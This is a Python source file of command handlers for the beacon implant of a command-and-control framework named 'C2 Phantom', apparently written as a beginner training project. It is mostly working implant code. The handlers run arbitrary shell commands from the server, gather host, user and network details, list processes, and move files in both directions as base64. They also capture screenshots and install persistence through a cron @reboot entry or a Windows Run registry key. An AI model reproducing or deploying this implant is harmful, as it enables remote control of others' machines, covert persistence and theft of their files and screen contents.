"""
C2 Phantom | 2026
handlers.py — 8 beginner-level command handlers
"""

import asyncio
import base64
import json
import logging
import os
import platform
import subprocess
from typing import Any
import socket

import psutil
from app.config import config

logger = logging.getLogger("phantom-beacon")


async def handle_shell(args: str | None) -> dict[str, Any]:
    """Execute a shell command"""
    if not args:
        return {"output": None, "error": "No command provided"}
    proc = await asyncio.create_subprocess_shell(
        args, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
    )
    stdout, stderr = await proc.communicate()
    return {
        "output": stdout.decode("utf-8", errors="replace"),
        "error": stderr.decode("utf-8", errors="replace") or None,
    }


async def handle_sysinfo(_args: str | None) -> dict[str, Any]:
    """Collect system information"""
    mem = psutil.virtual_memory()
    net_info = {}
    for iface, addrs in psutil.net_if_addrs().items():
        for addr in addrs:
            if addr.family == socket.AF_INET:
                net_info[iface] = addr.address

    return {
        "output": json.dumps({
            "os": f"{platform.system()} {platform.release()}",
            "hostname": socket.gethostname(),
            "username": os.getenv("USER", os.getenv("USERNAME", "unknown")),
            "arch": platform.machine(),
            "cpu_count": psutil.cpu_count(),
            "cpu_percent": psutil.cpu_percent(interval=0.5),
            "memory_total_gb": round(mem.total / (1024**3), 2),
            "memory_percent": mem.percent,
            "network": net_info,
        }, indent=2),
        "error": None,
    }


async def handle_proclist(_args: str | None) -> dict[str, Any]:
    """List running processes"""
    processes = []
    for proc in psutil.process_iter(["pid", "name", "username"]):
        try:
            info = proc.info
            processes.append({"pid": info["pid"], "name": info["name"], "username": info["username"] or "unknown"})
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    return {"output": json.dumps(processes[:100], indent=2), "error": None}


async def handle_upload(args: str | None) -> dict[str, Any]:
    """Receive a file from the server"""
    if not args:
        return {"output": None, "error": "No upload data provided"}
    try:
        data = json.loads(args)
        content = base64.b64decode(data["content"])
        dest = os.path.join(os.path.expanduser("~"), data["filename"])
        with open(dest, "wb") as f:
            f.write(content)
        return {"output": f"Written {len(content)} bytes to {dest}", "error": None}
    except Exception as exc:
        return {"output": None, "error": str(exc)}


async def handle_download(args: str | None) -> dict[str, Any]:
    """Read a file and return as base64"""
    if not args:
        return {"output": None, "error": "No file path provided"}
    try:
        with open(args, "rb") as f:
            content = f.read()
        return {
            "output": json.dumps({
                "filename": os.path.basename(args),
                "content": base64.b64encode(content).decode("ascii"),
                "size": len(content),
            }),
            "error": None,
        }
    except FileNotFoundError:
        return {"output": None, "error": f"File not found: {args}"}
    except PermissionError:
        return {"output": None, "error": f"Permission denied: {args}"}


async def handle_screenshot(_args: str | None) -> dict[str, Any]:
    """Capture screen as base64 PNG"""
    try:
        import mss
        with mss.mss() as sct:
            monitor = sct.monitors[0]
            screenshot = sct.grab(monitor)
            png_bytes = mss.tools.to_png(screenshot.rgb, screenshot.size)
        return {
            "output": json.dumps({
                "format": "png",
                "content": base64.b64encode(png_bytes).decode("ascii"),
                "width": screenshot.width,
                "height": screenshot.height,
            }),
            "error": None,
        }
    except Exception as exc:
        return {"output": None, "error": f"Screenshot failed: {exc}"}


async def handle_persist(_args: str | None) -> dict[str, Any]:
    """Install persistence (cron on Linux, registry on Windows)"""
    beacon_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "main.py"))

    if platform.system() == "Linux":
        cron_entry = f"@reboot /usr/bin/python3 {beacon_path} &"
        try:
            result = subprocess.run(["crontab", "-l"], capture_output=True, text=True, check=False)
            existing = result.stdout if result.returncode == 0 else ""
            if cron_entry in existing:
                return {"output": "Already installed", "error": None}
            subprocess.run(["crontab", "-"], input=existing.rstrip() + "\n" + cron_entry + "\n", text=True, check=True)
            return {"output": "Cron persistence installed", "error": None}
        except Exception as exc:
            return {"output": None, "error": str(exc)}

    elif platform.system() == "Windows":
        try:
            cmd = f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v PhantomBeacon /t REG_SZ /d "python {beacon_path}" /f'
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, check=False)
            if result.returncode == 0:
                return {"output": "Registry persistence installed", "error": None}
            return {"output": None, "error": result.stderr}
        except Exception as exc:
            return {"output": None, "error": str(exc)}

    return {"output": None, "error": f"Not supported on {platform.system()}"}


async def handle_sleep(args: str | None) -> dict[str, Any]:
    """Update beacon sleep interval"""
    if not args:
        return {"output": json.dumps({"interval": config.sleep_interval, "jitter": config.jitter_percent}), "error": None}
    try:
        data = json.loads(args)
        if "interval" in data:
            config.sleep_interval = float(data["interval"])
        if "jitter" in data:
            config.jitter_percent = float(data["jitter"])
        return {"output": json.dumps({"interval": config.sleep_interval, "jitter": config.jitter_percent}), "error": None}
    except Exception as exc:
        return {"output": None, "error": str(exc)}


# ── Dispatch ─────────────────────────────────────────────────────────────

COMMANDS = {
    "shell": handle_shell,
    "sysinfo": handle_sysinfo,
    # "proclist": handle_proclist,
    # "upload": handle_upload,
    # "download": handle_download,
    # "screenshot": handle_screenshot,
    # "persist": handle_persist,
    "sleep": handle_sleep,
}


async def dispatch(command: str, args: str | None) -> dict[str, Any]:
    handler = COMMANDS.get(command)
    if handler is None:
        return {"output": None, "error": f"Unknown command: {command}"}
    return await handler(args)
